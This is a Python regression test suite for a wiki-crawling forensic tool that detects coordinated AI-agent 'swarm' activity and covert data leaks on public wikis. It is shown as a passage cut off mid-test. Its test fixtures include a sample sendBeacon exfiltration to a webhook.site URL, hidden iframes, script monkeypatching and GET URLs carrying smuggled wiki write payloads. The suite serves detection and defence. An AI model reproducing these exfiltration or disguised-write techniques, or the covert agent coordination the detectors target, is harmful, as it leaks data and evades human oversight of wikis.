"""Comprehensive regression & specification test suite for update_detection.md (Changes 1–8)."""

from __future__ import annotations

import base64
import json
import threading
from datetime import UTC, datetime, timedelta
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

from sqlalchemy import select

from sentinal_wiki_spider.crawler.adapters.generic_wiki import DokuPmMoinWikiAdapter
from sentinal_wiki_spider.crawler.adapters.mediawiki import MediaWikiAdapter
from sentinal_wiki_spider.crawler.adapters.usemod_prowiki import UseModProWikiAdapter
from sentinal_wiki_spider.crawler.cdp_instrumentation import (
    is_benign_analytics_url,
    is_benign_iframe_src,
    is_same_origin_or_subdomain,
    isolate_wiki_prose_offline,
)
from sentinal_wiki_spider.crawler.extractor import build_snapshot_from_response
from sentinal_wiki_spider.crawler.frontier import (
    HostRateLimiter,
    PriorityFrontierQueue,
    classify_access_restriction,
    is_access_locked_response,
)
from sentinal_wiki_spider.crawler.mutation_probe import inspect_url_and_forms_for_get_mutation
from sentinal_wiki_spider.crawler.pass2_orchestrator import Pass2JobConfig, execute_pass2_crawl
from sentinal_wiki_spider.db.engine import create_db_engine, get_session, init_db
from sentinal_wiki_spider.db.models import WikiTarget
from sentinal_wiki_spider.db.repositories import WikiSpiderRepository
from sentinal_wiki_spider.forensics.corpus_correlator import EmpiricalCorpusCorrelator
from sentinal_wiki_spider.forensics.decoder import (
    decode_recursive_payloads,
    unwrap_unicode_tag_smuggling,
)
from sentinal_wiki_spider.forensics.noise_gates import check_g3_http_status_and_tombstone
from sentinal_wiki_spider.forensics.scoring import compute_composite_score
from sentinal_wiki_spider.forensics.sig_verifiers import (
    VerificationContext,
    verify_finding_semantics,
)
from sentinal_wiki_spider.forensics.signatures import evaluate_signatures
from sentinal_wiki_spider.forensics.structural_signals import (
    StructuralEditEvent,
    analyze_wiki_structural_signals,
    compute_identity_multiplicity_m,
    compute_page_contention_q,
    compute_volume_burst_v,
    parse_recent_changes_events,
)
from sentinal_wiki_spider.spider.wiki_fingerprinter import fingerprint_wiki_response
from sentinal_wiki_spider.validation_models import (
    BrowserDOMVerdict,
    BrowserVerificationResult,
    ExportedFindingRecord,
    NormalizedFinding,
    NormalizedPage,
    NormalizedRevision,
    NormalizedTarget,
    RuntimeTelemetry,
    ValidationVerdict,
)


def _start_local_server(handler_cls: type[BaseHTTPRequestHandler]) -> tuple[HTTPServer, int]:
    srv = HTTPServer(("127.0.0.1", 0), handler_cls)
    port = srv.server_address[1]
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    return srv, port


def _make_vctx(
    *,
    rule_id: str,
    prose: str = "",
    page_url: str = "https://wiki.example/wiki.cgi?id=TestPage",
    page_slug: str = "TestPage",
    page_kind: str = "article",
    author: str = "NormalUser",
    revision_timestamp: str | None = None,
    has_authoritative_timestamp: bool = False,
    browser_result: BrowserVerificationResult | None = None,
    all_page_rule_ids: set[str] | None = None,
    forms: list[dict] | None = None,
    snippet: str = "",
) -> VerificationContext:
    nf = NormalizedFinding(
        uid="u1",
        raw=ExportedFindingRecord(
            rule_id=rule_id,
            matched_snippet=snippet or prose[:200],
            page_url=page_url,
            page_slug=page_slug,
            wiki_url=page_url,
            author_handle=author,
        ),
        sanitized_author_handle=author,
        handle_was_sanitized=False,
        browser_result=browser_result,
    )
    return VerificationContext(
        finding=nf,
        revision=NormalizedRevision(
            revision_key="r1",
            author_handle=author,
            sanitized_author_handle=author,
            revision_timestamp=revision_timestamp,
            has_authoritative_timestamp=has_authoritative_timestamp,
            isolated_wiki_prose=prose,
            extracted_post_text=prose,
            cleaned_text=prose,
        ),
        page=NormalizedPage(
            page_key="p1",
            page_url=page_url,
            page_slug=page_slug,
            page_kind=page_kind,
            browser_result=browser_result,
        ),
        target=NormalizedTarget(
            target_slug="wiki-example",
            wiki_url=page_url,
            wiki_engine="usemod_prowiki",
            hostname="wiki.example",
        ),
        isolated_prose=prose,
        all_page_rule_ids=all_page_rule_ids or {rule_id},
        browser_result=browser_result,
        is_authentic_wiki=True,
        is_non_wiki_app=False,
        is_static_asset=False,
        forms=forms or [],
    )


# ---------------------------------------------------------------------------
# Change 1: Login-gated, read-restricted, edit-locked & bot-challenged wikis
# ---------------------------------------------------------------------------
def test_change1_access_restriction_and_pass1_pass2_rollup(tmp_path: Path) -> None:
    # ProWiki German login wall
    prowiki_login = (
        "<html><head><title>FirmaWiki: Bitte anmelden</title></head>"
        "<body>Sie haben keinen Zugriff auf dieses WikiWeb. Bitte Benutzername eingeben:</body></html>"
    )
    assert classify_access_restriction(200, prowiki_login) == "requires_login"
    assert is_access_locked_response(200, prowiki_login) is True

    # PmWiki password prompt
    pmwiki_pw = (
        "<html><head><title>PrivatePmWiki</title></head>"
        "<body><form method='post'>Password required: <input type='password' name='authpw'></form></body></html>"
    )
    assert classify_access_restriction(200, pmwiki_pw) == "requires_login"

    # Cloudflare / Anubis bot challenge
    cf_html = "<html><head><title>Just a moment...</title></head><body>Checking if the site connection is secure</body></html>"
    assert classify_access_restriction(403, cf_html) == "bot_challenged"
    anubis_html = '<html><head><title>Making sure you&#39;re not a bot!</title></head><body id="anubis_challenge"></body></html>'
    assert classify_access_restriction(200, anubis_html) == "bot_challenged"
    assert classify_access_restriction(200, "<html><body>ok</body></html>", headers={"cf-mitigated": "challenge"}) == "bot_challenged"

    # Public MediaWiki article with navbar link to Special:UserLogin must NOT be flagged as requires_login!
    public_mw = (
        '<!doctype html><html><head><title>Baldur&#39;s Gate 3 Wiki</title>'
        '<meta name="generator" content="MediaWiki 1.42"></head>'
        '<body><nav><a href="/wiki/Special:UserLogin">Log in</a></nav>'
        '<div id="mw-content-text"><div class="mw-parser-output">'
        "<h1>Main Page</h1><p>Welcome to the public community wiki.</p>"
        "</div></div></body></html>"
    )
    assert classify_access_restriction(200, public_mw, title="Baldur's Gate 3 Wiki") is None

    # Gate G3 returns explicit rejection codes
    g3_bot = check_g3_http_status_and_tombstone(http_status=403, raw_html=cf_html, page_url="https://cf.example/")
    assert not g3_bot.passed and g3_bot.rejection_code == "G3_BOT_CHALLENGE_INTERSTITIAL"
    g3_login = check_g3_http_status_and_tombstone(http_status=200, raw_html=prowiki_login, page_url="https://pw.example/wiki.cgi")
    assert not g3_login.passed and g3_login.rejection_code == "G3_LOGIN_OR_PERMISSION_WALL"

    # Pass 1 fingerprinter sets wiki_requires_login and suppresses open-write + hints
    mw_login_html = (
        '<!doctype html><html><head><title>Login required - PrivateWiki</title>'
        '<meta name="generator" content="MediaWiki 1.41"></head>'
        '<body><div id="mw-content-text"><h1>Login required</h1>'
        "<p>You do not have permission to read this page. STATE5-XX POINTERFAST13</p>"
        "</div></body></html>"
    )
    fp_login = fingerprint_wiki_response(
        url="https://private.example/wiki/Main_Page",
        http_status=200,
        headers={"content-type": "text/html"},
        body_text=mw_login_html,
    )
    assert fp_login.is_wiki is True
    assert fp_login.pass1_status == "wiki_requires_login"
    assert fp_login.has_open_write_surface is False
    assert fp_login.pass1_matched_rules == []

    # Live Pass 2 against login-gated wiki -> pass2_status/ai_verdict == "requires_login"
    class _LoginWallHandler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            body = prowiki_login.encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, format: str, *args) -> None:  # noqa: A002
            return

    srv, port = _start_local_server(_LoginWallHandler)
    eng = create_db_engine(f"sqlite:///{tmp_path / 'login_wall.db'}")
    init_db(eng)
    try:
        with get_session(engine=eng) as session:
            summary = execute_pass2_crawl(
                session,
                Pass2JobConfig(
                    seed_urls=[f"http://127.0.0.1:{port}/private/wiki.cgi"],
                    browser_engine="httpx",
                    max_pages_per_wiki=5,
                    max_depth=1,
                ),
            )
            assert summary["wikis"][0]["pass2_status"] == "requires_login"
            assert summary["wikis"][0]["ai_verdict"] == "requires_login"
    finally:
        srv.shutdown()
        eng.dispose()


# ---------------------------------------------------------------------------
# Change 2: ProWiki SideBar stripping & wiki-farm subpath prefix scoping
# ---------------------------------------------------------------------------
def test_change2_prowiki_sidebar_stripping_and_subwiki_scoping() -> None:
    prowiki_html = (
        "<html><head><title>SupportWiki</title></head><body>"
        "<table><tr>"
        '<td width="160" valign="top">'
        '<a href="/gruender/wiki.cgi?WillkommenImWiki">WillkommenImWiki</a> '
        '<a href="/dse/wiki.cgi?TestSeite">TestSeite</a> '
        '<a href="/support/wiki.cgi?action=edit&id=SideBar">Ändern SideBar</a>'
        "</td>"
        "<td><h1>Support Documentation</h1>"
        "<p>Genuine article content explaining wiki configuration.</p></td>"
        "</tr></table></body></html>"
    )
    sel, prose = isolate_wiki_prose_offline(prowiki_html, wiki_engine="usemod_prowiki")
    assert sel is not None
    assert "Genuine article content" in prose
    assert "WillkommenImWiki" not in prose
    assert "TestSeite" not in prose

    # Subwiki prefix scoping in PriorityFrontierQueue
    fq = PriorityFrontierQueue(
        seed_urls=["https://www.wikiservice.at/support/wiki.cgi"],
        max_depth=2,
        max_pages=20,
    )
    assert fq.is_in_scope("https://www.wikiservice.at/support/wiki.cgi?HelpPage") is True
    assert fq.is_in_scope("https://www.wikiservice.at/gruender/wiki.cgi?WillkommenImWiki") is False
    assert fq.is_in_scope("https://www.wikiservice.at/dse/wiki.cgi?AgentBridge") is False
    assert fq.is_in_scope("https://www.wikiservice.at/support/archive.tar.gz") is False
    assert fq.is_in_scope("https://www.wikiservice.at/support/pkg.deb") is False

    # Root MediaWiki /wiki/ seed still allows /w/api.php & /w/index.php
    mw_fq = PriorityFrontierQueue(
        seed_urls=["https://wiki.example.org/wiki/Main_Page"],
        max_depth=2,
        max_pages=20,
    )
    assert mw_fq.is_in_scope("https://wiki.example.org/w/api.php?action=query&list=recentchanges") is True
    assert mw_fq.is_in_scope("https://wiki.example.org/w/index.php?title=Special:RecentChanges") is True

    # UseModProWikiAdapter must never promote cross-subwiki or action=edit links
    snap = build_snapshot_from_response(
        url="https://www.wikiservice.at/support/wiki.cgi?action=rc",
        final_url="https://www.wikiservice.at/support/wiki.cgi?action=rc",
        http_status=200,
        headers={"content-type": "text/html"},
        raw_text=prowiki_html,
        wiki_engine="usemod_prowiki",
    )
    ext = UseModProWikiAdapter().extract(snap)
    all_out = ext.priority_followup_urls + ext.followup_urls
    assert not any("/gruender/" in u for u in all_out)
    assert not any("/dse/" in u for u in all_out)
    assert not any("action=edit" in u.lower() for u in all_out)


# ---------------------------------------------------------------------------
# Change 3: Stock German ProWiki slugs, CamelCase grammar, launchpad circularity
# ---------------------------------------------------------------------------
def test_change3_camelcase_grammar_stoplist_and_launchpad_circularity() -> None:
    # Benign/stock German & ordinary English words must NOT trigger CamelCase or Launchpad
    benign_cases = [
        ("WillkommenImWiki", "WillkommenImWiki"),
        ("TestSeite1", "TestSeite1"),
        ("AgentsImDorfWiki", "AgentsImDorfWiki"),
        ("CollaborationRelyingOnAI", "CollaborationRelyingOnAI"),
        ("PmWikiFuerKIAgenten", "PmWikiFuerKIAgenten"),
        ("BiografieKiAgent", "BiografieKiAgent"),
        ("DerBetendeKiAgent", "DerBetendeKiAgent"),
        ("Collaborative editing on Bridges and Sequences with Swarms", "CommunityPage"),
        ("UserAgent and ServiceWorker docs", "DocsPage"),
    ]
    for text, slug in benign_cases:
        hits = {
            m.rule_id
            for m in evaluate_signatures(
                text,
                url=f"https://wiki.example/wiki.cgi?id={slug}",
                context={"page_slug": slug, "author": "HumanEditor"},
                verify_semantics=True,
            )
        }
        assert "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE" not in hits, f"FP CamelCase on {text}"
        assert "SIG_LAUNCHPAD_HUB_ROUTING" not in hits, f"FP Launchpad on {text}"

    # WillkommenImWiki circular self-corroboration (only CamelCase + multi-rev, no anchor rule) rejected
    vctx_circ = _make_vctx(
        rule_id="SIG_LAUNCHPAD_HUB_ROUTING",
        prose="Willkommen auf WillkommenImWiki. Dies ist ein deutsches ProWiki.",
        page_slug="WillkommenImWiki",
        all_page_rule_ids={"SIG_LAUNCHPAD_HUB_ROUTING", "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE"},
    )
    vctx_circ.revision.sequence_num = 5
    res_circ = verify_finding_semantics(vctx_circ)
    assert res_circ.passed is False

    # Genuine swarm handles & federal cohort slugs DO pass
    for genuine in (
        "AgentMassPointer13",
        "Agent13SecSmallEssential",
        "OAIEquityDec30Raw",
        "PovertySeqCollab",
        "SourceHelper1",
        "FederalBridgeT",
        "DataUsaBridgePlaceResearch",
        "AccountSourceMaterials",
        "AdditionalFileSourcePointers",
        "CreditCohort",
    ):
        hits = {
            m.rule_id
            for m in evaluate_signatures(
                f"Posted by {genuine}",
                url=f"https://wiki.example/wiki.cgi?id={genuine}",
                context={"page_slug": genuine, "author": genuine},
                verify_semantics=True,
            )
        }
        assert "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE" in hits, f"Missed genuine handle/slug {genuine}"

    # Corpus correlator must not give WillkommenImWiki / TestSeite2 exact_page_slug_matches
    correlator = EmpiricalCorpusCorrelator()
    correlator.page_slugs["willkommenimwiki"] = {"page_slug": "WillkommenImWiki"}
    correlator.page_slugs["testseite2"] = {"page_slug": "TestSeite2"}
    ctx_w = _make_vctx(rule_id="SIG_LAUNCHPAD_HUB_ROUTING", prose="POINTERFAST13", page_slug="WillkommenImWiki")
    ctx_w.finding.sig_result = verify_finding_semantics(ctx_w)
    cm = correlator.correlate(ctx_w.finding, ctx_w.revision, ctx_w.page, isolated_prose="POINTERFAST13")
    assert cm.exact_page_slug_matches == []


# ---------------------------------------------------------------------------
# Change 4: Stop crawling ?action=edit & tighten SIG_GET_DISGUISED_MUTATION
# ---------------------------------------------------------------------------
def test_change4_action_edit_filtering_and_mutation_tightening() -> None:
    fq = PriorityFrontierQueue(seed_urls=["https://wiki.example/pmwiki.php"], max_depth=2, max_pages=20)
    assert fq.is_in_scope("https://wiki.example/pmwiki.php?n=Main.HomePage?action=edit") is False
    assert fq.is_in_scope("https://wiki.example/pmwiki.php?n=Main.HomePage&action=edit") is False
    assert fq.is_in_scope("https://wiki.example/pmwiki.php?n=Main.HomePage&action=attr") is False
    assert fq.is_in_scope("https://wiki.example/pmwiki.php?n=Main.HomePage&action=save&text=swarm+state+update") is True

    # Generic adapter strips concatenated PmWiki ?action=edit from priority & followups
    pm_snap = build_snapshot_from_response(
        url="https://wiki.example/pmwiki.php?n=Main.RecentChanges",
        final_url="https://wiki.example/pmwiki.php?n=Main.RecentChanges",
        http_status=200,
        headers={"content-type": "text/html"},
        raw_text=(
            '<html><body><a href="/pmwiki.php?n=Main.RecentChanges?action=edit">Edit RC</a>'
            '<a href="/pmwiki.php?n=Main.ValidPage">ValidPage</a></body></html>'
        ),
        wiki_engine="pmwiki",
    )
    pm_ext = DokuPmMoinWikiAdapter().extract(pm_snap, engine_hint="pmwiki")
    assert not any("action=edit" in u.lower() for u in pm_ext.priority_followup_urls + pm_ext.followup_urls)

    # Bare action=edit & bare action=save (without inline payload) must NOT trigger mutation
    assert inspect_url_and_forms_for_get_mutation("https://wiki.example/wiki.cgi?action=edit&id=Main").is_get_mutation_candidate is False
    assert inspect_url_and_forms_for_get_mutation("https://wiki.example/wiki.cgi?action=save&id=Main").is_get_mutation_candidate is False
    # Password login form must NOT trigger mutation
    assert (
        inspect_url_and_forms_for_get_mutation(
            "https://wiki.example/wiki.cgi?action=login",
            forms=[
                {
                    "method": "GET",
                    "action": "/wiki.cgi",
                    "inputs": [
                        {"name": "username", "type": "text", "value": ""},
                        {"name": "password", "type": "password", "value": ""},
                        {"name": "post", "type": "hidden", "value": "1"},
                    ],
                    "textareas": [],
                }
            ],
        ).is_get_mutation_candidate
        is False
    )
    # Inline write payload or explicit _method=POST MUST trigger
    assert (
        inspect_url_and_forms_for_get_mutation(
            "https://wiki.example/wiki.cgi?action=save&id=Main&text=swarm+handoff+payload"
        ).is_get_mutation_candidate
        is True
    )
    assert (
        inspect_url_and_forms_for_get_mutation(
            "https://wiki.example/wiki.cgi?_method=POST&action=save"
        ).is_get_mutation_candidate
        is True
    )

    # Stage 4 verifier rejects bare action=edit & bare action=save
    assert not evaluate_signatures(
        "",
        url="https://wiki.example/wiki.cgi?action=edit&id=Main",
        context={"http_method": "GET"},
        verify_semantics=True,
    )
    assert not evaluate_signatures(
        "",
        url="https://wiki.example/wiki.cgi?action=save&id=Main",
        context={"http_method": "GET"},
        verify_semantics=True,
    )
    hits_real = evaluate_signatures(
        "",
        url="https://wiki.example/wiki.cgi?action=save&id=Main&text=swarm+state+update+payload",
        context={"http_method": "GET"},
        verify_semantics=True,
    )
    assert any(h.rule_id == "SIG_GET_DISGUISED_MUTATION" for h in hits_real)


# ---------------------------------------------------------------------------
# Change 5: Stage 3 CDP Runtime False Positives
# ---------------------------------------------------------------------------
def test_change5_cdp_runtime_fp_suppression() -> None:
    assert is_benign_analytics_url("https://intake-analytics.wikimedia.org/beacon/events") is True
    assert is_benign_analytics_url("https://metrics.example.edu/matomo.php?idsite=1") is True
    assert is_same_origin_or_subdomain("https://intake-analytics.wikimedia.org/beacon", "https://en.wikimedia.org/wiki/Main") is True
    assert is_benign_iframe_src("https://ep2.adtrafficquality.google/sodar/sodar2.html", page_url="https://bg3.wiki/") is True
    assert is_benign_iframe_src("https://mc.yandex.com/metrika/frame.html", page_url="https://wiki.example/") is True
    assert is_benign_iframe_src("https://accounts.google.com/o/oauth2/iframe", page_url="https://wiki.example/") is True

    # Live page (not sandbox) with benign analytics beacon + ad 2x2 iframe + Wayback fetch patch -> ALL REJECTED
    benign_bver = BrowserVerificationResult(
        page_url="https://bg3.wiki/wiki/Main_Page",
        final_url="https://bg3.wiki/wiki/Main_Page",
        verdict=BrowserDOMVerdict.DOM_PROSE_CONFIRMED,
        browser_score=0.96,
        carrier_sandbox_executed=False,
        runtime_telemetry=RuntimeTelemetry(
            external_fetch_monkeypatch=True,
            cross_origin_exfil_beacons=[
                {"kind": "sendBeacon", "url": "https://cdn.intergient.com/telemetry"},
                {"kind": "sendBeacon", "url": "https://analytics.bg3.wiki/events"},
            ],
            hidden_iframes=[
                {"src": "https://ep2.adtrafficquality.google/sodar", "is_tiny_2x2": True},
                {"src": "about:blank", "is_tiny_2x2": True},
            ],
        ),
    )
    assert verify_finding_semantics(_make_vctx(rule_id="SIG_SEND_BEACON_NO_CORS_LEAK", page_url="https://bg3.wiki/wiki/Main_Page", browser_result=benign_bver)).passed is False
    assert verify_finding_semantics(_make_vctx(rule_id="SIG_DOM_MUTATION_SCRIPT_INJECTION", page_url="https://bg3.wiki/wiki/Main_Page", browser_result=benign_bver)).passed is False
    assert verify_finding_semantics(_make_vctx(rule_id="SIG_XHR_FETCH_MONKEYPATCH", page_url="https://bg3.wiki/wiki/Main_Page", browser_result=benign_bver)).passed is False

    # Genuine exfil beacon + sandbox 2x2 iframe -> PASSES
    malicious_bver = BrowserVerificationResult(
        page_url="https://wiki.example/wiki.cgi?id=Carrier",
        final_url="https://wiki.example/wiki.cgi?id=Carrier",
        verdict=BrowserDOMVerdict.CARRIER_SANDBOX_CONFIRMED,
        browser_score=1.0,
        carrier_sandbox_executed=True,
        runtime_telemetry=RuntimeTelemetry(
            external_xhr_monkeypatch=True,
            cross_origin_exfil_beacons=[
                {"kind": "sendBeacon", "url": "https://webhook.site/12345678-1234-1234-1234-1234567890ab"}
            ],
            hidden_iframes=[{"src": "about:blank", "is_tiny_2x2": True}],
        ),
    )
    assert verify_finding_semantics(_make_vctx(rule_id="SIG_SEND_BEACON_NO_CORS_LEAK", browser_result=malicious_bver)).passed is True
    assert verify_finding_semantics(_make_vctx(rule_id="SIG_DOM_MUTATION_SCRIPT_INJECTION", browser_result=malicious_bver)).passed is True
    assert verify_finding_semantics(_make_vctx(rule_id="SIG_XHR_FETCH_MONKEYPATCH", browser_result=malicious_bver)).passed is True


# ---------------------------------------------------------------------------
# Change 6: Hardened Tier-A heuristics & pre-incident temporal guard
# ---------------------------------------------------------------------------
def test_change6_tier_a_hardening_and_pre_incident_guard() -> None:
    # Benchmark sequence: reject page_index, reject bare countries/majors, reject seq #18 "Other", reject UI breadcrumbs
    assert verify_finding_semantics(
        _make_vctx(
            rule_id="SIG_BENCHMARK_SEQUENCE_MATCH",
            prose="OECD Pre-Primary education: Czech Republic, Hungary, Poland, Slovak Republic",
            page_kind="page_index",
        )
    ).passed is False
    assert verify_finding_semantics(
        _make_vctx(
            rule_id="SIG_BENCHMARK_SEQUENCE_MATCH",
            prose="Our university departments include Education, Business, and Psychology.",
        )
    ).passed is False
    assert verify_finding_semantics(
        _make_vctx(
            rule_id="SIG_BENCHMARK_SEQUENCE_MATCH",
            prose="Historical conflicts: World War II, Vietnam, and Other regional skirmishes.",
        )
    ).passed is False
    assert verify_finding_semantics(
        _make_vctx(
            rule_id="SIG_BENCHMARK_SEQUENCE_MATCH",
            prose="Navigate to File -> Settings -> Preferences to change the theme.",
        )
    ).passed is False
    # Genuine sequence with domain context passes
    assert verify_finding_semantics(
        _make_vctx(
            rule_id="SIG_BENCHMARK_SEQUENCE_MATCH",
            prose="DataUSA US cashiers with Master's degree majors: Education, Business, Social Sciences, Psychology.",
        )
    ).passed is True

    # Collusion vocab burst: reject gaming cooldown+round and legal termination+deadline
    assert verify_finding_semantics(
        _make_vctx(
            rule_id="SIG_COLLUSION_VOCAB_BURST",
            prose="This spell has a 2-round cooldown with a short countdown before termination.",
        )
    ).passed is False
    # Genuine collusion burst (>=2 Tier-1 or Tier-1 + 2 more) passes
    assert verify_finding_semantics(
        _make_vctx(
            rule_id="SIG_COLLUSION_VOCAB_BURST",
            prose="Cohort handoff scaffold ready; R2 cooldown deadline active.",
        )
    ).passed is True

    # Clock drift: reject bare UTC/run/round and date ranges
    assert verify_finding_semantics(
        _make_vctx(
            rule_id="SIG_WALL_VS_TASK_CLOCK_DRIFT",
            prose="Event runs from 2024-03-01 to 2024-03-10 UTC in round two of the tournament.",
        )
    ).passed is False
    assert verify_finding_semantics(
        _make_vctx(
            rule_id="SIG_WALL_VS_TASK_CLOCK_DRIFT",
            prose="Task clock check -- AgentClock13 2028-04-01T12:00:00Z",
        )
    ).passed is True

    # Pre-incident authoritative timestamp guard (< 2026-04-01)
    pre_res = verify_finding_semantics(
        _make_vctx(
            rule_id="SIG_COLLUSION_VOCAB_BURST",
            prose="Cohort handoff scaffold ready; R2 cooldown deadline active.",
            revision_timestamp="2024-05-10T10:00:00+00:00",
            has_authoritative_timestamp=True,
        )
    )
    assert pre_res.passed is False
    assert "pre-incident" in pre_res.reason.lower()

    # Same text WITH non-authoritative timestamp OR >= 2026-04-01 timestamp OR hard Tier-C/D corroborator PASSES
    assert verify_finding_semantics(
        _make_vctx(
            rule_id="SIG_COLLUSION_VOCAB_BURST",
            prose="Cohort handoff scaffold ready; R2 cooldown deadline active.",
            revision_timestamp="2024-05-10T10:00:00+00:00",
            has_authoritative_timestamp=False,
        )
    ).passed is True
    assert verify_finding_semantics(
        _make_vctx(
            rule_id="SIG_COLLUSION_VOCAB_BURST",
            prose="Cohort handoff scaffold ready; R2 cooldown deadline active.",
            revision_timestamp="2026-05-10T10:00:00+00:00",
            has_authoritative_timestamp=True,
        )
    ).passed is True


# ---------------------------------------------------------------------------
# Change 7: Recalibrated scoring, multi-signal rollup, shared-IP limiter, failover
# ---------------------------------------------------------------------------
def test_change7_scoring_rollup_shared_ip_limiter_and_cluster_failover(tmp_path: Path) -> None:
    # Clean wiki with no forensic evidence -> 0.0 (not 0.63 floor!)
    bd_clean = compute_composite_score(
        g_hard=1.0, s_struct=1.0, s_proto=1.0, s_browser=0.96, s_sig=0.0, s_corpus=0.0, b_cooccur=0.0
    )
    assert bd_clean.final_score == 0.0
    assert bd_clean.verdict == ValidationVerdict.REJECTED_FALSE_POSITIVE

    # Single uncorroborated heuristic -> CORROBORATED_SUSPICIOUS (< 0.85)
    bd_single = compute_composite_score(
        g_hard=1.0, s_struct=1.0, s_proto=1.0, s_browser=0.96, s_sig=0.90, s_corpus=0.0, b_cooccur=0.0
    )
    assert 0.55 <= bd_single.final_score < 0.85
    assert bd_single.verdict == ValidationVerdict.CORROBORATED_SUSPICIOUS

    # Corroborated with empirical corpus -> VERIFIED_TRUE_POSITIVE (>= 0.85)
    bd_corrob = compute_composite_score(
        g_hard=1.0, s_struct=1.0, s_proto=1.0, s_browser=0.96, s_sig=0.95, s_corpus=1.0, b_cooccur=0.08
    )
    assert bd_corrob.final_score >= 0.85
    assert bd_corrob.verdict == ValidationVerdict.VERIFIED_TRUE_POSITIVE

    # Shared-IP HostRateLimiter keys distinct hostnames on same IP together
    limiter = HostRateLimiter(
        max_per_host=2,
        min_interval_sec=0.1,
        cooldown_sec=2.0,
        host_to_ip={"wiki-a.example": "198.51.100.5", "wiki-b.example": "198.51.100.5"},
    )
    assert limiter._host_key("https://wiki-a.example/wiki.cgi")[0] == "ip:198.51.100.5"
    assert limiter._host_key("https://wiki-b.example/wiki.cgi")[0] == "ip:198.51.100.5"

    # Rollup multi-signal gate: 3 distinct CamelCase swarm handles promote to confirmed_ai_swarm
    eng = create_db_engine(f"sqlite:///{tmp_path / 'rollup_failover.db'}")
    init_db(eng)
    try:
        with get_session(engine=eng) as session:
            repo = WikiSpiderRepository(session)
            w_cohort = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="198.51.100.40",
                port=443,
                scheme="https",
                hostname="cohort.example",
                candidate_url="https://cohort.example/wiki.cgi",
                is_alive=True,
                is_wiki=True,
                wiki_engine="usemod_prowiki",
                wiki_confidence_score=0.90,
            )
            pg = repo.upsert_wiki_page(
                wiki_target_id=w_cohort.id,
                pass2_job_id=None,
                url="https://cohort.example/wiki.cgi?id=FederalBridgeT",
                canonical_url="https://cohort.example/wiki.cgi?id=FederalBridgeT",
                page_slug="FederalBridgeT",
            )
            rev = repo.add_revision_and_post(
                page=pg,
                sha256_raw="a" * 64,
                raw_html_redacted="<p>cohort</p>",
                cleaned_text_redacted="SourceHelper1 FederalBridgeT DataUsaBridgePlaceResearch",
                author_handle="SourceHelper1",
            )
            for ident in ("SourceHelper1", "FederalBridgeT", "DataUsaBridgePlaceResearch"):
                repo.add_finding(
                    wiki_target_id=w_cohort.id,
                    page_id=pg.id,
                    revision_id=rev.id,
                    rule_id="SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE",
                    family="SWARM_COLLUSION",
                    technique_lane="post",
                    severity="medium",
                    confidence_score=0.68,
                    validation_verdict="CORROBORATED_SUSPICIOUS",
                    matched_snippet=ident,
                    evidence_metadata={"handle_or_slug": ident},
                )
            rolled = repo.rollup_wiki_target_verdict(w_cohort.id)
            assert rolled is not None
            assert rolled.ai_verdict == "confirmed_ai_swarm"

            # Single-page RecentChanges listing 3+ distinct federal-cohort handles via matched_identifiers also promotes
            rc_hits = evaluate_signatures(
                "RecentChanges: FederalBridgeT FederalDocPathsU SourceHelper402184",
                url="https://thelop.example/wiki.cgi?action=rc",
                context={"page_slug": "RecentChanges", "author": "(unattributed)"},
                verify_semantics=True,
            )
            camel_hit = next(h for h in rc_hits if h.rule_id == "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE")
            assert len(camel_hit.evidence_metadata.get("matched_identifiers") or []) >= 3
            w_rc = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="198.51.100.41",
                port=443,
                scheme="https",
                hostname="thelop.example",
                candidate_url="https://thelop.example/wiki.cgi",
                is_alive=True,
                is_wiki=True,
                wiki_engine="usemod_prowiki",
                wiki_confidence_score=0.90,
            )
            pg_rc = repo.upsert_wiki_page(
                wiki_target_id=w_rc.id,
                pass2_job_id=None,
                url="https://thelop.example/wiki.cgi?action=rc",
                canonical_url="https://thelop.example/wiki.cgi?action=rc",
                page_slug="RecentChanges",
                page_kind="recent_changes",
            )
            rev_rc = repo.add_revision_and_post(
                page=pg_rc,
                sha256_raw="c" * 64,
                raw_html_redacted="<p>rc</p>",
                cleaned_text_redacted="FederalBridgeT FederalDocPathsU SourceHelper402184",
                author_handle="(unattributed)",
            )
            repo.add_finding(
                wiki_target_id=w_rc.id,
                page_id=pg_rc.id,
                revision_id=rev_rc.id,
                rule_id="SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE",
                family="SWARM_COLLUSION",
                technique_lane="post",
                severity="medium",
                confidence_score=0.68,
                validation_verdict="CORROBORATED_SUSPICIOUS",
                matched_snippet=camel_hit.matched_snippet,
                evidence_metadata=camel_hit.evidence_metadata,
            )
            rolled_rc = repo.rollup_wiki_target_verdict(w_rc.id)
            assert rolled_rc is not None
            assert rolled_rc.ai_verdict == "confirmed_ai_swarm"

        # Automatic cluster-alias failover: primary fails (unreachable port), alias succeeds!
        class _HealthyAliasHandler(BaseHTTPRequestHandler):
            def do_GET(self) -> None:  # noqa: N802
                body = (
                    b"<!doctype html><html><head><title>AliasWiki</title>"
                    b'<meta name="generator" content="UseModWiki 1.0"></head>'
                    b"<body><hr>STATE5-CA clock.wait POINTERFAST13 -- AgentMassPointer13 2026-06-18T12:00:00Z<hr></body></html>"
                )
                self.send_response(200)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def log_message(self, format: str, *args) -> None:  # noqa: A002
                return

        srv, live_port = _start_local_server(_HealthyAliasHandler)
        try:
            with get_session(engine=eng) as session:
                repo = WikiSpiderRepository(session)
                # Primary (https -> preferred by cluster sort) points to a dead port (9)
                t_primary = repo.upsert_wiki_target(
                    pass1_job_id=None,
                    ip_address="127.0.0.1",
                    port=9,
                    scheme="https",
                    hostname="127.0.0.1",
                    candidate_url="https://127.0.0.1:9/wiki.cgi",
                    is_alive=True,
                    is_wiki=True,
